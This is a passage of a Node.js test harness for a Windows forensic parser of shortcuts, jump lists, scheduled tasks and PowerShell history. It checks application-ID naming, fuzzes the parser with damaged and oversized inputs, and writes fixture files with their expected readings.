    ["5319275A.WhatsAppDesktop_cv1g1gvanyjgm!App", "WhatsApp"], ["Telegram.TelegramDesktop", "Telegram"], ["SpotifyAB.SpotifyMusic_zpdnekdrzrea0!Spotify", "Spotify"],
    ["Claude_pzs8sxrjxfjjc!Claude", "Claude"], ["zoom.us.Zoom Video Meetings", "Zoom"], ["Microsoft.Windows.Shell.RunDialog", "Run"], ["Brave", "Brave"], ["Chromium", "Chromium"],
    ["ChromeBeta", "Google Chrome"], ["ChromeCanary", "Google Chrome"], ["MSEdge.UserData.Profile1", "Microsoft Edge"], ["MSEdge.UserData.Profile2", "Microsoft Edge"],
    ["MSEdge.UserData.Profile3", "Microsoft Edge"], ["MSEdge.UserData.Profile4", "Microsoft Edge"], ["MSEdge.UserData.Profile5", "Microsoft Edge"], ["Chrome.UserData.Profile1", "Google Chrome"],
    ["Chrome.UserData.Profile2", "Google Chrome"], ["Chrome.UserData.Profile3", "Google Chrome"], ["Chrome.UserData.Profile4", "Google Chrome"], ["Chrome.UserData.Profile5", "Google Chrome"],
    ["Microsoft.Office.MSPUB.EXE.15", "Publisher"], ["Microsoft.Office.VISIO.EXE.15", "Visio"], ["Microsoft.Office.WINPROJ.EXE.15", "Project"], ["Microsoft.Office.lync.exe.15", "Skype for Business"],
    [OFFICE + "16\\EXCEL.EXE", "Excel 2016"], [OFFICE + "16\\POWERPNT.EXE", "PowerPoint 2016"], [OFFICE + "16\\OUTLOOK.EXE", "Outlook 2016"], [OFFICE + "15\\POWERPNT.EXE", "PowerPoint 2013"],
    [OFFICE + "15\\OUTLOOK.EXE", "Outlook 2013"], [PF + "\\Microsoft Office\\Office14\\POWERPNT.EXE", "PowerPoint 2010"], [PF + "\\Microsoft Office\\Office14\\OUTLOOK.EXE", "Outlook 2010"],
    [PF + "\\Microsoft Office\\Office15\\WINWORD.EXE", "Word 2013"], [PF + "\\Microsoft Office\\Office15\\EXCEL.EXE", "Excel 2013"], [PF + "\\Microsoft Office\\Office16\\WINWORD.EXE", "Word 2016"],
    [PF + "\\Microsoft Office\\Office16\\EXCEL.EXE", "Excel 2016"], [OFFICE + "12\\OUTLOOK.EXE", "Outlook 2007"], ["TheDocumentFoundation.LibreOffice.Writer", "LibreOffice Writer"],
    ["TheDocumentFoundation.LibreOffice.Calc", "LibreOffice Calc"], ["TheDocumentFoundation.LibreOffice.Impress", "LibreOffice Impress"],
    ["TheDocumentFoundation.LibreOffice.Startcenter", "LibreOffice"], [SYS + "\\cmd.exe", "Command Prompt"], [SYS86 + "\\cmd.exe", "Command Prompt"], [SYS + "\\calc.exe", "Calculator"],
    [SYS + "\\mstsc.exe", "Remote Desktop"], [WIN + "\\regedit.exe", "Registry Editor"], [SYS + "\\Taskmgr.exe", "Task Manager"], [SYS + "\\mmc.exe", "Microsoft Management Console"],
    [SYS + "\\WindowsPowerShell\\v1.0\\PowerShell_ISE.exe", "PowerShell ISE"], [SYS86 + "\\WindowsPowerShell\\v1.0\\PowerShell_ISE.exe", "PowerShell ISE"],
    [SYS + "\\mshta.exe", "HTML Application host (mshta)"], [SYS + "\\wscript.exe", "Windows Script Host"], [SYS + "\\rundll32.exe", "rundll32"], [SYS + "\\xpsrchvw.exe", "XPS Viewer"],
    [SYS + "\\charmap.exe", "Character Map"], [SYS + "\\msinfo32.exe", "System Information"], [PF + "\\Internet Explorer\\iexplore.exe", "Internet Explorer"],
    [PF + "\\PowerShell\\7\\pwsh.exe", "PowerShell"], [PF + "\\Mozilla Firefox\\firefox.exe", "Firefox"], [PF + "\\WinSCP\\WinSCP.exe", "WinSCP"], [PF + "\\TeamViewer\\TeamViewer.exe", "TeamViewer"],
    [PF86 + "\\AnyDesk\\AnyDesk.exe", "AnyDesk"], [PF + "\\RustDesk\\rustdesk.exe", "RustDesk"], [PF + "\\FileZilla FTP Client\\filezilla.exe", "FileZilla"],
    [PF86 + "\\FileZilla FTP Client\\filezilla.exe", "FileZilla"], ["SimonTatham.Pageant", "Pageant"], ["SimonTatham.PuTTYgen", "PuTTYgen"], [PF + "\\PuTTY\\putty.exe", "PuTTY"],
    [PF86 + "\\PuTTY\\putty.exe", "PuTTY"], [PF + "\\Wireshark\\Wireshark.exe", "Wireshark"], [PF86 + "\\Advanced IP Scanner\\advanced_ip_scanner.exe", "Advanced IP Scanner"],
    [PF + "\\Everything\\Everything.exe", "Everything"], [PF86 + "\\Everything\\Everything.exe", "Everything"], [PF + "\\KeePass Password Safe 2\\KeePass.exe", "KeePass"],
    [PF86 + "\\KeePass Password Safe 2\\KeePass.exe", "KeePass"], [PF + "\\KeePassXC\\KeePassXC.exe", "KeePassXC"], [PF + "\\Oracle\\VirtualBox\\VirtualBox.exe", "VirtualBox"],
    [PF86 + "\\VMware\\VMware Workstation\\vmware.exe", "VMware Workstation"], [PF86 + "\\VMware\\VMware Player\\vmplayer.exe", "VMware Player"], [PF + "\\nodejs\\node.exe", "Node.js"],
    [PF86 + "\\Adobe\\Acrobat DC\\Acrobat\\Acrobat.exe", "Adobe Acrobat"], [PF86 + "\\Adobe\\Acrobat 10.0\\Acrobat\\Acrobat.exe", "Adobe Acrobat"],
    [PF86 + "\\Adobe\\Acrobat 11.0\\Acrobat\\Acrobat.exe", "Adobe Acrobat"], [PF86 + "\\Adobe\\Acrobat 9.0\\Acrobat\\Acrobat.exe", "Adobe Acrobat"],
    [PF86 + "\\Foxit Software\\Foxit Reader\\FoxitReader.exe", "Foxit Reader"], [PF86 + "\\Foxit Software\\Foxit PDF Reader\\FoxitPDFReader.exe", "Foxit Reader"],
    [PF + "\\SumatraPDF\\SumatraPDF.exe", "SumatraPDF"], [PF + "\\IrfanView\\i_view64.exe", "IrfanView"], [PF86 + "\\IrfanView\\i_view32.exe", "IrfanView"],
    [PF + "\\paint.net\\PaintDotNet.exe", "Paint.NET"], [PF + "\\Sublime Text\\sublime_text.exe", "Sublime Text"], [PF + "\\Sublime Text 3\\sublime_text.exe", "Sublime Text"],
    ["Apple.iTunes", "iTunes"], [PF86 + "\\Steam\\steam.exe", "Steam"], [PF86 + "\\Winamp\\winamp.exe", "Winamp"], [PF + "\\Windows Media Player\\wmplayer.exe", "Windows Media Player"],
    [PF86 + "\\Windows Media Player\\wmplayer.exe", "Windows Media Player"], [PF86 + "\\Dropbox\\Client\\Dropbox.exe", "Dropbox"],
  ];
  const bytes = FIXTURES["9b9cdc69c1c24e2b.automaticDestinations-ms"](), said = (id) => R.read(bytes, where(id + ".automaticDestinations-ms", RECENT, 0, T)).what.replace(/^Jump list of /, "");
  const wrong = KNOWN.map(([textOf, name]) => [textOf, name, appId(textOf), said(appId(textOf))]).filter((row) => row[1] !== row[3]);
  // Quick Access names itself in a way that is not published, so its id is taken as widely recorded.
  return { checked: KNOWN.length, wrong, quickAccess: said("5f7b5f1e01b83767"), padded: said("0a61657a5e5dfbdc"), unknown: said("1122334455667788"), notAnId: said("holiday photos") };
}

// ---- damage
function damaged() {
  let seed = 20260312;
  const random = () => { seed = (seed + 0x6d2b79f5) | 0; let t = Math.imul(seed ^ (seed >>> 15), 1 | seed); t = (t + Math.imul(t ^ (t >>> 7), 61 | t)) ^ t; return ((t ^ (t >>> 14)) >>> 0) / 4294967296; };
  const pick = (n) => Math.floor(random() * n);
  const PS = HOME + "PowerShell\\PSReadLine", AUTO = RECENT + "\\AutomaticDestinations", jumpName = "9b9cdc69c1c24e2b.automaticDestinations-ms";
  const files = [
    ...["staff-list.xlsx.lnk", "2026.xlsx.lnk", "Updater.lnk"].map((n) => [FIXTURES[n](), where(n, RECENT, T - 9, T)]),
    [M.shortcut(HIDDEN), where("Updater.lnk", RECENT, T - 9, T)], [M.shortcut(PADDED), where("Invoice.pdf.lnk", RECENT, T - 9, T)],
    [FIXTURES[jumpName](), where(jumpName, AUTO, 0, T)], [M.jumpList({ version: 1, entries: JUMPS }), where(jumpName, AUTO, 0, T)],
    [M.jumpList({ version: 6, entries: JUMPS.map((e) => ({ ...e, more: 700 })) }), where(jumpName, AUTO, 0, T)],
    [M.jumpList({ entries: Array.from({ length: 40 }, (_, i) => ({ path: `C:\\Users\\j.example\\Documents\\report ${i}.docx`, t: T - i, args: i === 3 ? "y".repeat(5000) : "" })) }), where(jumpName, AUTO, 0, T)],
    [CUSTOM(), where("5d696d521de238c3.customDestinations-ms", RECENT + "\\CustomDestinations", 0, T)],
    [FIXTURES.Updater(), where("Updater", TASKS, 0, 0, "")], [HANDLER, where("Tidy", TASKS, 0, 0, "")], [text(HISTORY), where("ConsoleHost_history.txt", PS, 0, T)],
  ];
  const tally = { reads: 0, results: 0, nulls: 0, plainErrors: 0, otherErrors: [], slowest: 0, opened: 0, openErrors: 0, differ: 0 };
  const attempt = (bytes, w) => {
    const started = process.hrtime.bigint();
    tally.reads++;
    let got;
    try { got = R.read(bytes, w); if (got === null) tally.nulls++; else { JSON.stringify(got); tally.results++; } }
    catch (e) { if (e && e.constructor === Error && /^[A-Z].*\.$/.test(e.message)) tally.plainErrors++; else if (tally.otherErrors.length < 5) tally.otherErrors.push(String(e && e.stack || e).slice(0, 300)); }
    // Opened as well, with every kind of question: it must open whenever read() gives something.
    try {
      const file = R.look(bytes, w);
      if (file) { tally.opened++; for (const ask of [{}, { q: "e", offset: 1, limit: 5 }, { at: "xml" }]) { const v = file.view(ask); if (!v.title || !(v.text !== undefined || v.rows.length <= v.total)) throw new TypeError("a view with no title or too many rows"); JSON.stringify(v); } }
      if (got !== undefined && !file !== !got) tally.differ++;
    } catch (e) { if (e && e.constructor === Error && /^[A-Z].*\.$/.test(e.message)) tally.openErrors++; else if (tally.otherErrors.length < 5) tally.otherErrors.push("look: " + String(e && e.stack || e).slice(0, 300)); }
    tally.slowest = Math.max(tally.slowest, Number(process.hrtime.bigint() - started) / 1e6);
  };
  for (const [bytes, w] of files) {
    // Cut short: at every length for the first 900 bytes, then at 80 lengths picked across the rest.
    for (let n = 0; n < Math.min(bytes.length, 900); n++) attempt(bytes.subarray(0, n), w);
    for (let i = 0; i < 80 && bytes.length > 900; i++) attempt(bytes.subarray(0, 900 + pick(bytes.length - 900)), w);
    // Scrambled: a few bytes changed, then a run of them set to FF or to zero (which makes chains that loop or run off the end).
    for (let i = 0; i < 400; i++) { const b = bytes.slice(); for (let k = 0, n = 1 + pick(8); k < n; k++) b[pick(b.length)] = pick(256); attempt(b, w); }
    for (let i = 0; i < 200; i++) { const b = bytes.slice(), from = pick(b.length), len = 1 + pick(600); b.fill(i % 3 === 0 ? 0xff : i % 3 === 1 ? 0 : pick(256), from, Math.min(b.length, from + len)); attempt(b, w); }
    // Every number in the first 600 bytes set, in turn, to 0xFFFFFFFF and to a small number.
    for (let o = 0; o + 4 <= Math.min(bytes.length, 600); o += 4) for (const v of [0xff, 0x00, 0x01]) { const b = bytes.slice(); b.fill(v, o, o + 4); if (v === 1) b.fill(0, o + 1, o + 4); attempt(b, w); }
  }
  // Noise behind each kind's first bytes, under each kind's name.
  const starts = [files[0][0].subarray(0, 76), files[3][0].subarray(0, 512), Uint8Array.of(2, 0, 0, 0), Uint8Array.of(0xff, 0xfe, 0x3c, 0, 0x54, 0, 0x61, 0, 0x73, 0, 0x6b, 0, 0x3e, 0), new Uint8Array(Buffer.from("<?xml version=\"1.0\"?><Task><Actions><Exec>")), new Uint8Array(0)];
  for (const start of starts) for (const [, w] of files) for (let i = 0; i < 40; i++) {
    const b = new Uint8Array(start.length + pick(5000));
    for (let k = 0; k < b.length; k++) b[k] = pick(256);
    b.set(start);
    attempt(b, w);
  }
  // A compound file whose table sends every sector back to itself, and one that is all chain.
  for (const fill of [0, 1, 2]) { const b = FIXTURES[jumpName]().slice(); for (let o = 512; o + 4 <= 1024; o += 4) new DataView(b.buffer).setUint32(o, fill === 2 ? (o - 512) / 4 + 1 : fill, true); attempt(b, files[3][1]); }
  // Large files: 24 MB that is nothing, the same named as each kind, and one that is all shortcut starts.
  const big = new Uint8Array(24 * 1024 ** 2);
  for (let k = 0; k < big.length; k += 4096) big[k] = pick(256);
  for (const [, w] of files) attempt(big, w);
  for (let o = 0; o + 76 <= big.length; o += 76) big.set(starts[0], o);
  attempt(big, files[7][1]);
  big.fill(0x4c);
  attempt(big, files[7][1]);
  big.set(starts[1]);
  attempt(big, files[3][1]);
  tally.slowest = Math.round(tally.slowest);
  return tally;
}

function fixtures(write) {
  const folder = path.resolve(root, "tests", "data", "links"), out = {};
  if (write) fs.mkdirSync(folder, { recursive: true });
  for (const [name, make] of Object.entries(FIXTURES)) {
    const bytes = Buffer.from(make()), file = path.join(folder, name);
    if (write) fs.writeFileSync(file, bytes);
    out[name] = { bytes: bytes.length, same: fs.existsSync(file) && fs.readFileSync(file).equals(bytes), again: Buffer.from(make()).equals(bytes) };
  }
  return out;
}

// Made-up files of every kind in a folder, and what Windows' own readers should say of each.
function write(folder) {
  fs.mkdirSync(folder, { recursive: true });
  const put = (name, bytes) => fs.writeFileSync(path.join(folder, name), Buffer.from(bytes)), out = { shortcuts: {}, jumps: {}, tasks: {} };
  for (const [name, link] of Object.entries({ ...LINKS, ...MORE_LINKS })) {
    put(name, M.shortcut(link));
    const isFolder = link.target.endsWith("\\"), target = isFolder ? link.target.slice(0, -1) : link.target;
    out.shortcuts[name] = { target, args: link.args || "", dir: isFolder ? "" : target.slice(0, target.lastIndexOf("\\")).replace(/^([a-z]:)$/i, "$1\\"), name: link.name || "", icon: (link.icon || "") + "," + (link.iconIndex || 0), style: link.show || 1 };
  }
  for (const [name, list] of Object.entries(JUMP_FILES)) { put(name, M.jumpList(list)); out.jumps[name] = { version: list.version || 4, paths: list.entries.map((e) => e.path) }; }
  for (const [name, task] of Object.entries(TASK_FILES)) {
    put(name + ".task", M.task(task));
    const trigger = typeof task.trigger === "string" ? task.trigger : task.trigger ? task.trigger.kind : "";
    out.tasks[name + ".task"] = { command: task.command, args: task.args || "", author: task.author || "", date: task.date ? new Date(task.date * 1000).toISOString().slice(0, 19) : "", runAs: task.runAs || task.author || "SYSTEM",
      hidden: !!task.hidden, triggers: trigger ? 1 : 0, type: { logon: 9, startup: 8, daily: 2, once: 1 }[trigger] || 0 };
  }
  return out;
}

const run = { cases, looks, programs, damaged, fixtures: () => fixtures(rest[0] === "write"), write: () => write(rest[0]),
  read: () => { try { return R.read(new Uint8Array(fs.readFileSync(rest[0])), where(rest[1], rest[2] || "", +rest[3] || 0, +rest[4] || 0)); } catch (e) { return { error: String(e.message) }; } } }[what];
if (!run) { console.error("Not a command: " + what); process.exit(1); }
process.stdout.write(JSON.stringify(run()));
